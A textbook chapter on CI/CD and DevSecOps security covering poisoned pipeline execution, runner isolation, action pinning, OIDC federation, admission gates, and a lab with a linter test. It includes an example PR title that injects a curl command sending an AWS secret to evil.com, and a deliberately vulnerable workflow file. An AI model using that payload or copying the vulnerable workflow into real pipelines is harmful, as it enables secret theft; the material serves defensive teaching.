# Chapter 26: CI/CD Pipeline & DevSecOps Security

> **Part:** Part VI — Software Supply Chain & DevSecOps
> **Thesis:** Your CI/CD pipeline holds production deployment keys and executes untrusted code—making it Tier-0 infrastructure that must be isolated, credential-free via OIDC, and guarded by cryptographic admission gates.
> **Target Depth:** Graduate Textbook + Senior Security Engineering Reference (~4,200 words)
> **Prerequisites:** Chapter 13 (Workload Identity/IAM), Chapter 18 (Containers/Admission), Chapter 25 (Supply Chain/SLSA/Sigstore) | **Sets Up:** Chapter 30 (Pipeline Telemetry)

---

Every modern organization automates testing, container builds, Terraform applies, and production rollouts through CI/CD platforms (`GitHub Actions`, `GitLab CI`, `Azure DevOps`, `Jenkins`). Because those pipelines must authenticate to container registries, Terraform state buckets, and production Kubernetes clusters, engineers routinely concentrate **Tier-0 administrative credentials** inside CI environment variables—while simultaneously executing pull-request code submitted by unvetted contributors or external open-source forks!

That combination turns CI/CD into one of the highest-leverage attack targets in enterprise infrastructure. An attacker does not need to breach a production firewall or find an application SQLi if a single crafted pull request title, `pull_request_target` checkout, persistent self-hosted runner, or hijacked third-party GitHub Action dumps production cloud secrets directly to an external server. This chapter dissects the **OWASP Top 10 CI/CD Security Risks**, demonstrates zero-standing-secret **OIDC federation** and **ephemeral egress-filtered runners**, and builds deployment admission gates that ensure only verified artifacts ever reach production.

---

## 26.1 CI/CD Threat Modeling & Attack Vectors

### 26.1.1 Poisoned Pipeline Execution (PPE) & PR-Triggered Injection

**What.** **Poisoned Pipeline Execution (PPE)** occurs when an attacker executes arbitrary commands inside a CI build runner by modifying source code, workflow files, `Makefile`/`package.json` test scripts, or untrusted event metadata. Two classic PPE mistakes dominate real-world breaches:
1. **`pull_request_target` + Unsafe Fork Checkout (`CWE-94`):** In GitHub Actions, `pull_request` runs fork PRs in a read-only unprivileged context *without* repository secrets. To post PR status comments or labels, developers switch triggers to `pull_request_target`—which **runs with full repo write tokens and production secrets**. If that workflow checks out the fork's untrusted PR code (`actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`) and runs `npm test`, `pytest`, or even a linter executing repo config files (`.eslintrc.js`, `conftest.py`), **any external attacker can execute arbitrary code stealing every CI secret**.
2. **Workflow Expression / Script Injection:** Interpolating untrusted Git metadata directly inside `run:` shell scripts (`echo "PR title: ${{ github.event.pull_request.title }}"` or `${{ github.head_ref }}`) lets an attacker open a PR titled `foo"; curl -d "$AWS_SECRET" https://evil.com; #`—executing shell injection inside the CI runner.

**Why (Formal & Adversarial Lens).** CI runners confuse **code under test (untrusted data)** with **trusted pipeline orchestration**. Passing untrusted GitHub event strings straight into Bash interpolations mirrors the exact data-vs.-code grammar collapse of SQLi/CMDi (Chapter 21).

**How.** Enforce three structural workflow invariants:
- Never check out untrusted PR head commits inside `pull_request_target` or `workflow_run` privileged contexts; split untrusted PR test execution (`pull_request`, zero secrets) cleanly from trusted comment/label posting (`workflow_run` downloading strictly non-executable JSON/coverage data validated before rendering).
- Never interpolate `${{ github.event.* }}` inside `run:` bash blocks; bind untrusted strings strictly into environment variables (`env: PR_TITLE: ${{ github.event.pull_request.title }}` and quote `"$PR_TITLE"` in bash).
- Enforce **minimal explicit `permissions:`** at workflow top level (`permissions: contents: read`), never default read-write `GITHUB_TOKEN`.

**Edge Cases & Failure Modes.** **Indirect PPE via Cache Poisoning** bypasses `pull_request` isolation cleanly: if a low-privilege fork PR job writes to a shared GitHub Actions cache key (`actions/cache`) that is later restored by a privileged `main` release job (for example, a cached `node_modules` or `.venv` directory), the fork PR silently injects trojanized bytecode into the release pipeline. Partition CI caches strictly by branch trust tier and verify artifact hashes before reuse.

---

### 26.1.2 Self-Hosted Runner Persistence & Lateral Movement

**What.** Organizations deploy **self-hosted CI runners** inside corporate VPCs to access private artifacts, use custom GPUs, or reduce hosted build costs. When multiple repositories or public forks share a **persistent (non-ephemeral) VM runner**, Job #1 from an untrusted PR or compromised microservice modifies `~/.bashrc` or `~/.ssh`, drops a persistent background process, hijacks `/usr/local/bin/docker`, or reads leftover `/tmp` credentials on disk—silently taking over Job #2 when a Tier-0 production deployment executes on that same host minutes later.

**Why (Formal & Adversarial Lens).** A persistent runner violates tenant and build isolation across time: **every job shares mutable disk, memory, Docker daemon socket (`/var/run/docker.sock`), host IAM instance profile (IMDS), and internal VPC network reachability** with all past and future jobs. Mounting `/var/run/docker.sock` inside a container-based runner is strictly equivalent to granting root on the host VM (Chapter 18.1).

**How.** Never attach persistent self-hosted runners to public repositories, and migrate internal runners to **ephemeral single-use microVMs** (`Firecracker`, `Kata Containers`, or Kubernetes **Actions Runner Controller (ARC)** ephemeral runners, Chapter 14.2.3) destroyed cleanly immediately after *one* job completes, building container images rootlessly (`BuildKit` / `Kaniko`, never mounted host Docker sockets), placed inside dedicated build subnets with zero lateral VPC access to production databases or IMDS.

**Edge Cases & Failure Modes.** Even ephemeral Kubernetes runner pods break isolation if multiple sensitivity tiers share the same underlying Kubernetes worker node without gVisor/Firecracker isolation, or if the runner pod runs with an overly broad Kubernetes ServiceAccount (`cluster-admin` or read access to sibling namespaces' Secrets). Partition build runner pools strictly by trust tier (Untrusted PR pool vs. Protected Production Release pool) on separate node groups.

---

### 26.1.3 Third-Party Action/Plugin Compromise & Mutable Tag Pinning

**What.** Most CI workflows import third-party actions (`uses: vendor/action@v3`), orb packages, or Jenkins plugins straight from public marketplaces. Git tags like `@v3` and branch refs like `@main` are **mutable pointers**: if an attacker phishes an action maintainer or compromises a widely used CI action repository, they silently repoint `@v3` across thousands of downstream enterprise repositories simultaneously to a malicious commit that dumps environment secrets and runner process memory (`/proc/self/mem`) directly into workflow logs or external webhooks.

**Why (Formal & Adversarial Lens).** Because GitHub Actions execute inside the exact same runner process and secret environment as the job step, referencing a mutable tag grants every transitive upstream maintainer continuous remote code execution over your CI secrets on every build. Even worse, **composite actions** and Docker-based actions referenced by SHA can themselves pull unpinned sub-actions or mutable Docker `:latest` tags unless inspected transitively.

**How.** Pin every external GitHub Action strictly to an **immutable 40-character full commit SHA** (`uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`), enforce SHA pinning organization-wide via GitHub Enterprise policies and CI linters (`zizmor`, `pinact`, OpenSSF Scorecard), allowlist only vetted partner organizations (`actions/*`, `aws-actions/*`, `sigstore/*`), and vendor high-criticality community actions into an audited internal organization mirror updated via reviewed Dependabot/Renovate PRs.

**Edge Cases & Failure Modes.** Watch for **Git SHA Impostor Commits**: because GitHub displays commits from forks under the parent repository's commit namespace, verify that pinned SHAs actually belong to an official tagged release on the upstream repository (automated by `zizmor` / Renovate digests) and audit composite actions so they do not internally invoke `curl | bash` against unpinned remote URLs.

| OWASP CI/CD Risk | Core Attack Mechanism | High-Leverage Control |
|---|---|---|
| **CICD-SEC-1: Flow Control** | Weak branch protection; direct pushes to `main` bypassing PR review | Mandatory signed commits + 2-person `CODEOWNERS` approval + rulesets |
| **CICD-SEC-2: IAM & Auth** | Over-scoped standing CI cloud keys & read-write `GITHUB_TOKEN` | Least-privilege `permissions: contents: read`; short-lived OIDC federation |
| **CICD-SEC-3: Dependency Chain** | Unpinned deps, dependency confusion, mutable `@v3` action tags | Hash-pinned lockfiles + 40-char commit SHA pinned actions (Ch. 25) |
| **CICD-SEC-4: Poisoned Pipeline (PPE)** | `pull_request_target` fork checkouts; `${{ github.event.* }}` shell injection | Untrusted PR isolation + `env:` variable binding + ephemeral runners |
| **CICD-SEC-5: PBAC / Runner Isolation** | Persistent shared runners; exposed `/var/run/docker.sock` | Ephemeral microVM single-use runners (`ARC`) destroyed per job |
| **CICD-SEC-6: Credential Hygiene** | Static `AWS_ACCESS_KEY_ID` secrets dumped in logs/memory | Zero static cloud secrets via OIDC; `step-security` secret masking |
| **CICD-SEC-8: Ungoverned 3rd-Party** | Compromised SaaS CI integrations / over-broad OAuth GitHub Apps | Audit & scope installed GitHub Apps; minimize webhook/token scopes |
| **CICD-SEC-9: Artifact Integrity** | Unsigned containers/packages overwritten in registry | SLSA L3 + Cosign keyless signing + Kubernetes admission verification |
| **CICD-SEC-10: Logging & Visibility** | Unmonitored workflow edits, runner spawns, & secret accesses | Stream GitHub/GitLab audit logs + egress DNS alerts into SIEM (Ch. 30) |

---

## 26.2 Hardened Build & Deployment Architecture

### 26.2.1 Ephemeral Isolated Runners & Egress Filtering

**What.** Even when builds execute inside ephemeral single-use runners, unrestricted outbound internet access allows any compromised `npm`/`PyPI` dependency or hijacked CI action to exfiltrate build tokens, source code, or OIDC credentials over HTTPS or DNS in milliseconds. **CI Egress Filtering** places a default-deny L4/L7 proxy or eBPF network monitor (`StepSecurity Harden-Runner`, Cilium DNS-aware NetworkPolicy, or Squid/Envoy allowlist proxy) on every build runner, permitting outbound connections strictly to approved registries (`pypi.org`, `registry.npmjs.org`, `ghcr.io`, `token.actions.githubusercontent.com`) and blocking everything else.

**Why (Formal & Adversarial Lens).** Exfiltration is the final link in nearly every CI/CD supply-chain attack (Codecov, `tj-actions/changed-files`, dependency confusion). Turning outbound runner network access from default-allow to default-deny cuts off attacker C2 and secret exfiltration even against zero-day malicious packages that pass every static scanner.

**How.** Deploy egress monitoring first in **audit mode** across pipelines to capture each job's baseline legitimate outbound DNS/TLS destinations, then switch release and production-deploy jobs to **block mode** with an explicit per-workflow domain allowlist, emitting any blocked egress attempt straight into SOC SIEM alerts (Chapter 30) as a high-confidence supply-chain intrusion indicator.

**Edge Cases & Failure Modes.** Watch for **Allowlisted-Domain Living-off-the-Land Exfiltration**: if a runner must contact `api.github.com` or `s3.amazonaws.com`, an attacker can abuse those permitted domains to exfiltrate secrets into an attacker-owned GitHub Gist or public S3 bucket unless egress policies restrict specific URL prefixes, AWS `aws:ResourceOrgID` VPC endpoint policies, or read-only proxy credentials.

---

### 26.2.2 Short-Lived OIDC Federation (GitHub/GitLab/ADO -> Cloud IAM)

**What.** Storing static long-lived `AWS_SECRET_ACCESS_KEY` or Azure Service Principal secrets inside CI secret stores creates severe blast radius: once extracted, static keys work from any attacker machine worldwide until manually rotated. **CI/CD OIDC Federation** eliminates static cloud keys completely: the CI control plane signs a short-lived (5–15 minute) OIDC JWT containing cryptographic claims (`sub: "repo:acme/payments:environment:production"`, `job_workflow_ref`, `sha`) and exchanges it directly with AWS STS (`AssumeRoleWithWebIdentity`), GCP Workload Identity Federation, or Azure Federated Credentials.

```mermaid
sequenceDiagram
    autonumber
    participant Runner as Ephemeral CI Runner (main branch, env=prod)
    participant GH as CI OIDC Provider (token.actions.githubusercontent.com)
    participant STS as Cloud STS / Workload Identity (AWS/GCP/Azure)
    participant Cloud as Production Registry / K8s Deploy

    Note over Runner,GH: Zero static cloud secrets stored in CI
    Runner->>GH: Request short-lived OIDC JWT (id-token: write)
    GH-->>Runner: Signed JWT (sub="repo:acme/api:environment:prod", exp=+5m)
    Runner->>STS: AssumeRoleWithWebIdentity(JWT)
    Note over STS: Verify JWT sig against GitHub JWKS<br/>Assert sub == "repo:acme/api:environment:prod"<br/>(Feature branches & forks REJECTED automatically)
    STS-->>Runner: Ephemeral 15-min STS Credentials (Deploy Role)
    Runner->>Cloud: Push Signed Digest & Deploy
```

**Why (Formal & Adversarial Lens).** Writing an overly broad AWS IAM OIDC trust condition such as `"StringLike": {"token.actions.githubusercontent.com:sub": "repo:acme/*"}` lets *any* developer opening *any* feature branch—or any low-sensitivity repository in the `acme` organization—assume the production deployment role. Pinning the trust policy strictly to exact `sub` and `job_workflow_ref` claims enforces cryptographic least privilege at the cloud IAM boundary.

**How.** Configure cloud IAM OIDC trust policies using **`StringEquals`** on exact `aud` (`sts.amazonaws.com`), `sub` (`repo:acme/payments:environment:production`), and (where supported) custom `job_workflow_ref` claims (`acme/payments/.github/workflows/release.yml@refs/heads/main`), grant `id-token: write` strictly to the single release job (never workflow-wide), and set STS session durations to the minimum needed for deployment (15 minutes).

**Edge Cases & Failure Modes.** Watch for **Repository Rename / Transfer Takeover** on public GitHub orgs (if an org deletes or renames `acme/old-repo` without revoking its cloud OIDC trust policy, another account could claim the name unless you also pin `repository_owner_id` and `repository_id` numeric claims) and **Protected Environment Bypass** if a repository admin weakens environment approval rules without organization-level ruleset locks.

---

### 26.2.3 Branch Protection, Signed Commits & Two-Person Review Enforcement

**What.** Even a hardened SLSA L3 OIDC pipeline faithfully deploys malicious code if an insider or compromised developer account pushes directly to `main`, approves their own pull request, or silently swaps a commit after review. **Source-Control Governance** enforces cryptographic commit authorship and independent peer review before code can trigger release pipelines.

**Why (Formal & Adversarial Lens).** Git's default author/committer metadata (`user.name`, `user.email`) is completely unauthenticated—anyone can commit locally as `"CTO <cto@acme.com>"`. Without signed commits, two-person review, and immutable rulesets, a single compromised developer laptop or leaked personal access token bypasses all downstream build security.

**How.** Enforce organization-level Git rulesets strictly:
- Require **Pull Request reviews ($\ge 2$ independent approvals)** from designated `CODEOWNERS`—especially on Tier-0 directories (`.github/workflows/`, `Dockerfile`, `terraform/`, `iam/`, and `authz/`).
- Enable **`dismiss_stale_reviews: true`** and **`require_last_push_approval: true`** so an author cannot push a malicious commit *after* receiving approval, block force pushes and branch deletions, require **cryptographically signed commits and tags** (SSH keys backed by hardware tokens or Sigstore `gitsign`), and bind **Protected Deployment Environments** (`environment: production`) to manual reviewer sign-off before OIDC credentials are minted.

**Edge Cases & Failure Modes.** Watch for **Admin Bypass Flags** (`do_not_enforce_on_administrators`) and **Bot Token Self-Approval** (where a shared CI automation bot holds write/approve permissions that a compromised PR workflow can invoke to approve itself); ensure rulesets apply uniformly to repository administrators and audit every emergency bypass alert in SIEM immediately.

---

## 26.3 Policy-as-Code & Deployment Admission Gates

### 26.3.1 Artifact Signing Verification & Binary Authorization

**What.** Securing the CI build achieves only half the defense if compromised registry credentials, a developer laptop with `kubectl`, or a mutable tag overwrite (`:v2.4`) can deploy arbitrary unsigned images straight into production clusters. **Deployment Admission Gates** (**Kyverno**, **OPA Gatekeeper**, **Sigstore Policy Controller**, **GCP Binary Authorization**) close the loop: production Kubernetes API servers verify Cosign keyless signatures and SLSA Build L3 provenance attestations—and mutate tags into verified immutable `@sha256:...` digests—before scheduling *any* container.

**Why (Formal & Adversarial Lens).** Without runtime admission enforcement, SLSA provenance and Cosign signatures are purely decorative logs: an attacker with `ecr:PutImage` or `kubectl set image` simply pushes an unsigned backdoored image and skips CI entirely. Admission controllers convert build provenance into a **mandatory fail-closed runtime invariant** (Complete Mediation, Chapter 1).

**How.** Deploy Kyverno `ClusterPolicy` rules with `verifyImages` pinning the exact OIDC issuer (`https://token.actions.githubusercontent.com`), exact workflow subject (`https://github.com/acme/payments/.github/workflows/release.yml@refs/heads/main`), `mutateDigest: true`, and `required: true`, while pairing image verification with Kubernetes Pod Security Standards (`restricted`, Chapter 18.2.2) so unsigned or privileged pods are rejected at admission time.

**Edge Cases & Failure Modes.** Never configure admission webhooks with `failurePolicy: Ignore` on production workloads (an attacker who DoSes the admission controller pod bypasses signature checks completely!), yet exclude `kube-system` control-plane namespaces carefully via `namespaceSelector` so a broken webhook cannot deadlock cluster recovery during node restarts.

---

### 26.3.2 Continuous Compliance & Automated Rollback Guardrails

**What.** **Continuous Compliance** replaces quarterly manual audit screenshots with automated, cryptographically signed policy-as-code checks running on every pull request and deployment—paired with progressive delivery (**canary / blue-green rollouts**) and automated health-budget rollbacks.

**Why (Formal & Adversarial Lens).** If a security gate takes 25 minutes or throws frequent false positives, engineers will demand permanent "emergency skip-CI" flags—turning the security gate into an operational liability during outages. Fast, deterministic PR guardrails combined with automated rollback guardrails align reliability engineering and security engineering around the exact same delivery pipeline.

**How.** Tier CI enforcement strictly by latency and certainty: run fast (<2 min) blocking checks on high-confidence invariants (secret leaks, 40-char SHA pinning, `pull_request_target` injection, AuthZ matrix tests, IaC critical checks), run slower deep scans (full CodeQL, container rebuild checks) asynchronously on mainline with SLA tracking, emit signed compliance evidence (SARIF + SLSA + SBOM) straight into immutable audit storage, and couple Argo Rollouts / Flagger canary analysis so elevated 5xx error rates or anomalous auth denials trigger automatic rollback within minutes.

**Edge Cases & Failure Modes.** Emergency break-glass deploys during a Tier-0 production outage are inevitable; rather than disabling admission gates globally, provide a **time-bounded, two-person-approved break-glass workflow** that records a high-priority SIEM alert and opens an automatic 24-hour remediation ticket to re-deploy through the standard attested pipeline.

---

### 26.3.3 Measuring DevSecOps Health (DORA + Security Metrics)

**What.** **DevSecOps Measurement** pairs classic **DORA delivery metrics** (Deployment Frequency, Lead Time for Changes, Change Failure Rate, Mean Time to Restore) with concrete **Pipeline Security Coverage Metrics** so security posture and engineering velocity are optimized jointly rather than traded off blindly.

**Why (Formal & Adversarial Lens).** Vanity metrics such as "total vulnerabilities closed" or "number of SAST scans run" tell leadership nothing about whether production pipelines are actually resistant to compromise—and often reward noisy busywork. Outcome-oriented structural coverage metrics expose real systemic exposure immediately.

**How.** Instrument five high-signal DevSecOps KPIs on an engineering dashboard updated daily from GitHub/GitLab APIs and Kubernetes admission logs: (1) **% of cloud deploys using short-lived OIDC** vs. static CI keys (target: 100%); (2) **% of external CI actions pinned to 40-char commit SHAs** (target: 100%); (3) **% of production workloads verified by SLSA L3 + Cosign admission** (target: 100% on Tier-0/1); (4) **CI Security Gate p95 latency and false-positive override rate** (keeping gate latency <2 min and override rate <5%); and (5) **Break-glass bypass count and secret-revocation MTTR** (target: <15 minutes).

**Edge Cases & Failure Modes.** Beware of **Goodhart's Law**: tying individual developer performance reviews to "zero SAST alerts" or "zero CVEs" incentivizes suppressing linter rules or pinning frozen unmaintained dependency versions rather than genuinely fixing underlying risks. Measure platform-level adoption of paved roads and remediation SLAs at the team/service level instead.

---

## 26.4 Case Study, Lab & Research Frontier

### 26.4.1 Case Study: Compromised GitHub Actions Tag Hijack & CI Secret Exfiltration

In March 2025, a real-world supply-chain compromise hit the widely used third-party GitHub Action **`tj-actions/changed-files`** (deployed across more than 23,000 repositories). Attackers compromised CI/PAT credentials associated with the action's maintenance automation (chained from an earlier `reviewdog/action-setup` compromise), silently rewrote existing version tags (`@v1` through `@v45`) to point at a malicious commit containing a Python memory-dumper script, and forced downstream CI workflows running on tag-pinned references (`uses: tj-actions/changed-files@v44`) to dump AWS keys, npm tokens, GitHub PATs, and private keys straight into public workflow build logs. Repositories that **pinned actions strictly by 40-character commit SHA** and **replaced static cloud secrets with branch-scoped OIDC** emerged completely unscathed—confirming decisively why mutable `@v44` tag references are an unacceptable production vulnerability.

---

### 26.4.2 Engineering Lab: Auditing & Hardening a Vulnerable CI/CD Pipeline

**Objective.** Inside `labs/ch26-cicd-hardening/`, audit a vulnerable GitHub Actions workflow containing four classic CI/CD flaws (`pull_request_target` fork checkout, `${{ github.event.pull_request.title }}` bash injection, mutable `@v4` tag pinning, and static `AWS_SECRET_ACCESS_KEY` usage), write an automated CI workflow policy linter (`ch26_workflow_linter.py`) that catches all four flaws, and verify the hardened OIDC + SHA-pinned replacement passes cleanly!

**Setup.** Compare `vuln-ci.yml` vs. `hardened-ci.yml`:

```yaml
# vuln-ci.yml (4 CRITICAL CI/CD VULNERABILITIES!)
on:
  pull_request_target:   # VULN 1: Privileged trigger with secrets!
permissions: write-all   # VULN 2: Over-scoped GITHUB_TOKEN!
jobs:
  test-and-deploy:
    runs-on: self-hosted # VULN 3: Shared persistent runner on PR!
    steps:
      - uses: actions/checkout@v4  # VULN 4: Mutable tag + checks out untrusted fork PR!
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: |
          echo "Testing PR: ${{ github.event.pull_request.title }}" # VULN 5: Shell injection!
          npm test
        env:
          AWS_SECRET_ACCESS_KEY: ${{ secrets.PROD_AWS_SECRET }} # VULN 6: Static cloud secret exposed to PR!
```

```yaml
# hardened-ci.yml (Separated Untrusted Test vs. Protected OIDC Release!)
on:
  push:
    branches: ["main"]
permissions:
  contents: read
  id-token: write # Strictly scoped for short-lived OIDC exchange only!
jobs:
  deploy-prod:
    runs-on: ubuntu-latest # Ephemeral isolated hosted runner
    environment: production # Protected approval gate + OIDC sub bound to env=production!
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2 (40-char SHA pinned!)
      - uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/prod-oidc-deploy
          aws-region: us-east-1
      - name: Safe Env Binding (Zero Shell Interpolation!)
        env:
          COMMIT_MSG: ${{ github.event.head_commit.message }}
        run: printf 'Deploying commit: %s\n' "$COMMIT_MSG"
```

Now run `test_ch26_cicd.py` (`pyyaml` or pure-Python line/regex/AST checker):

```python
# test_ch26_cicd.py
import re

def audit_github_workflow_text(yml_text: str) -> list[str]:
    issues: list[str] = []
    if "pull_request_target" in yml_text and "pull_request.head" in yml_text:
        issues.append("CICD-PPE: pull_request_target checks out untrusted PR head ref")
    if "write-all" in yml_text:
        issues.append("CICD-IAM: overly permissive permissions: write-all")
    if re.search(r"run:.*\$\{\{\s*github\.event\.", yml_text, re.DOTALL):
        # Flag direct ${{ github.event.* }} inside run blocks (outside env: keys)
        for line in yml_text.splitlines():
            if "${{ github.event." in line and "PR_TITLE:" not in line and "COMMIT_MSG:" not in line and "ref:" not in line:
                issues.append(f"CICD-INJECT: Direct ${{ github.event.* }} interpolation in shell line: {line.strip()}")
    for m in re.finditer(r"uses:\s+([A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+)@([^\s#]+)", yml_text):
        action, ref = m.group(1), m.group(2)
        if not re.fullmatch(r"[0-9a-f]{40}", ref):
            issues.append(f"CICD-PIN: Action '{action}@{ref}' is NOT pinned to a 40-char commit SHA")
    if "AWS_SECRET_ACCESS_KEY" in yml_text:
        issues.append("CICD-SECRET: Static AWS_SECRET_ACCESS_KEY detected; use OIDC federation")
    return issues

def test_workflow_security_linter():
    vuln = """
on:
  pull_request_target:
permissions: write-all
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
        env:
          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_KEY }}
"""
    hardened = """
on:
  push:
    branches: ["main"]
permissions:
  contents: read
  id-token: write
jobs:
  deploy:
    environment: production
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - name: Safe print
        env:
          COMMIT_MSG: ${{ github.event.head_commit.message }}
        run: printf '%s\\n' "$COMMIT_MSG"
"""
    findings = audit_github_workflow_text(vuln)
    assert len(findings) >= 5
    assert audit_github_workflow_text(hardened) == []
```

**Verification.** Run `.venv/bin/pytest -q test_ch26_cicd.py` (`1 passed`), and in real repositories pair this pattern with OpenSSF **`zizmor`** and **`scorecard`** to audit all `.github/workflows/*.yml` files automatically on every PR!

---

### 26.4.3 MS Exercises & PhD Open Problems

#### MS Applied & Analytical Exercises

1. **STRIDE for a Multi-Environment CI/CD Factory:** Draw a numbered DFD covering Developer Laptop -> Git Repo -> PR Runner -> Main Release Runner -> Container Registry -> Staging/Prod K8s Clusters, and enumerate 8 STRIDE threats mapped to OWASP `CICD-SEC-1..10` controls.
2. **AWS OIDC Trust-Policy Audit:** Compare three AWS IAM Role `Condition` blocks for GitHub OIDC (`StringLike sub: repo:acme/*`, `StringEquals sub: repo:acme/api:ref:refs/heads/main`, and `StringEquals sub: repo:acme/api:environment:production`) and show how an attacker exploits the first two via a rogue PR or non-prod workflow.
3. **Two-Stage Untrusted PR Commenter:** Design a split workflow using `pull_request` + `workflow_run` so external forks get rich linting/coverage feedback posted on PRs *without* ever accessing repo write tokens or secrets.

#### PhD Open Research Problems

1. **Formal Verification of CI/CD Workflow Permission Graphs:** Complex multi-repo pipelines chain reusable workflows, `workflow_run` artifacts, self-hosted runner groups, and cloud OIDC policies—creating subtle indirect privilege escalation paths analogous to Cloud IAM graphs (Chapter 13). How can graph/SMT analysis prove non-reachability from untrusted fork events to production IAM roles across an entire GitHub/GitLab organization?
2. **Hermetic Build-Cache Isolation Without Thrashing Performance:** Shared CI build caches (`sccache`, Bazel remote cache, Docker layer caches) dramatically accelerate builds yet reintroduce cross-branch **cache poisoning** if a low-privilege PR populates a cache key read later by a `main` release build! How can cryptographically partitioned, tenant-scoped hermetic caching preserve speed while guaranteeing zero cache-poisoning crossover?

---

## Key Takeaways

- **Treat CI/CD as Tier-0 infrastructure:** Separate untrusted PR execution (`pull_request`, zero secrets) from privileged release/comment pipelines, bind untrusted event inputs into `env:` vars, and enforce `permissions: contents: read`.
- **Eliminate static CI cloud keys and mutable tags:** Authenticate deploys strictly via branch/environment-scoped **OIDC federation** and pin 100% of external actions to immutable **40-character commit SHAs**.
- **Run ephemeral isolated builds and enforce admission gates:** Destroy single-use runners after every job, filter outbound egress, and block production deploys lacking valid SLSA/Cosign signatures.
